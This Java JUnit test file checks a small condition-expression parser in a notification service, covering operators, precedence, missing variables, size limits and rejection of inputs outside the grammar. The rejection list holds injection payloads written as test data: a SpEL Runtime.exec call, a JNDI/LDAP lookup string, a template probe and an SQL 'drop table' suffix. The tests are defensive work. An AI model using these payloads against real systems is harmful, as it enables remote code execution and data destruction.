package com.yuanyuan.notification.domain;

import static org.assertj.core.api.Assertions.assertThat;
import static org.assertj.core.api.Assertions.assertThatThrownBy;

import java.util.Map;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.ValueSource;

class ConditionExprTest {

    private static boolean eval(String expr, Map<String, String> vars) {
        return ConditionExpr.parse(expr).test(vars);
    }

    @Test
    void designExamples() {
        assertThat(eval("failReason == AUTH_REQUIRED", Map.of("failReason", "AUTH_REQUIRED")))
                .isTrue();
        assertThat(eval("failReason == AUTH_REQUIRED", Map.of("failReason", "OTHER")))
                .isFalse();
        assertThat(eval("tag:plat.oversize", Map.of("tags", "a, plat.oversize,b")))
                .isTrue();
        assertThat(eval("tag:plat.oversize", Map.of("tags", "plat.oversize2"))).isFalse();
        assertThat(eval("tag:plat.oversize", Map.of())).isFalse();
    }

    @Test
    void operatorsPrecedenceAndMissingVariables() {
        Map<String, String> v = Map.of("a", "1", "b", "2");
        assertThat(eval("a == 1 && b == 2", v)).isTrue();
        assertThat(eval("a == 9 || b == 2", v)).isTrue();
        assertThat(eval("a == 9 || a == 1 && b == 9", v)).isFalse();
        assertThat(eval("(a == 9 || a == 1) && b == 2", v)).isTrue();
        assertThat(eval("!(a == 1)", v)).isFalse();
        assertThat(eval("!!(a == 1)", v)).isTrue();
        assertThat(eval("a in (1, 3)", v)).isTrue();
        assertThat(eval("a in (2, 3)", v)).isFalse();
        assertThat(eval("a == \"1\"", v)).isTrue();
        assertThat(eval("title == \"Two words\"", Map.of("title", "Two words"))).isTrue();
        // 缺失变量
        assertThat(eval("c == 1", v)).isFalse();
        assertThat(eval("c != 1", v)).isTrue();
        assertThat(eval("c in (1)", v)).isFalse();
        assertThat(ConditionExpr.parse("a == 1").test(null)).isFalse();
    }

    @Test
    void reportsFields() {
        assertThat(ConditionExpr.parse("a == 1 && (b != 2 || tag:x) && c in (1)")
                        .fields())
                .containsExactlyInAnyOrder("a", "b", "c", "tags");
    }

    @ParameterizedTest
    @ValueSource(
            strings = {
                "T(java.lang.Runtime).getRuntime().exec('id')",
                "${jndi:ldap://evil}",
                "#{7*7}",
                "#root",
                "a == 1; drop table x",
                "new java.io.File(\"x\")",
                "a.b == 1",
                "a.class == 1",
                "a == (1)",
                "a ==",
                "== 1",
                "a",
                "a == 1 &&",
                "a == 1 b == 2",
                "(a == 1",
                "a in ()",
                "a in (1,)",
                "a == 'x'",
                "a == \"x",
                "1a == 1",
                "tag:",
                "   "
            })
    void rejectsNotInGrammar(String expr) {
        assertThatThrownBy(() -> ConditionExpr.parse(expr))
                .as(expr)
                .isInstanceOf(ConditionExpr.InvalidConditionException.class);
    }

    @Test
    void rejectsPathologicalInput() {
        assertThatThrownBy(() -> ConditionExpr.parse("a == 1 || ".repeat(26) + "a == 1"))
                .isInstanceOf(ConditionExpr.InvalidConditionException.class); // 超长
        assertThatThrownBy(() -> ConditionExpr.parse("(".repeat(20) + "a == 1" + ")".repeat(20)))
                .isInstanceOf(ConditionExpr.InvalidConditionException.class); // 嵌套
        assertThatThrownBy(() -> ConditionExpr.parse("!".repeat(30) + "a == 1"))
                .isInstanceOf(ConditionExpr.InvalidConditionException.class);
        assertThatThrownBy(() -> ConditionExpr.parse("a in (" + "1,".repeat(70) + "1)"))
                .isInstanceOf(ConditionExpr.InvalidConditionException.class); // 词元数
        assertThatThrownBy(() -> ConditionExpr.parse(null)).isInstanceOf(ConditionExpr.InvalidConditionException.class);
    }

    @Test
    void valuesAreNeverEvaluated() {
        // 值里写什么都只是字符串
        assertThat(eval("a == \"T(java.lang.Runtime)\"", Map.of("a", "T(java.lang.Runtime)")))
                .isTrue();
        assertThat(eval("a == \"${x}\"", Map.of("a", "${x}"))).isTrue();
    }

    @Test
    void isBlankMeansNoFilter() {
        assertThat(ConditionExpr.isBlank(null)).isTrue();
        assertThat(ConditionExpr.isBlank("  ")).isTrue();
        assertThat(ConditionExpr.isBlank("a == 1")).isFalse();
    }
}
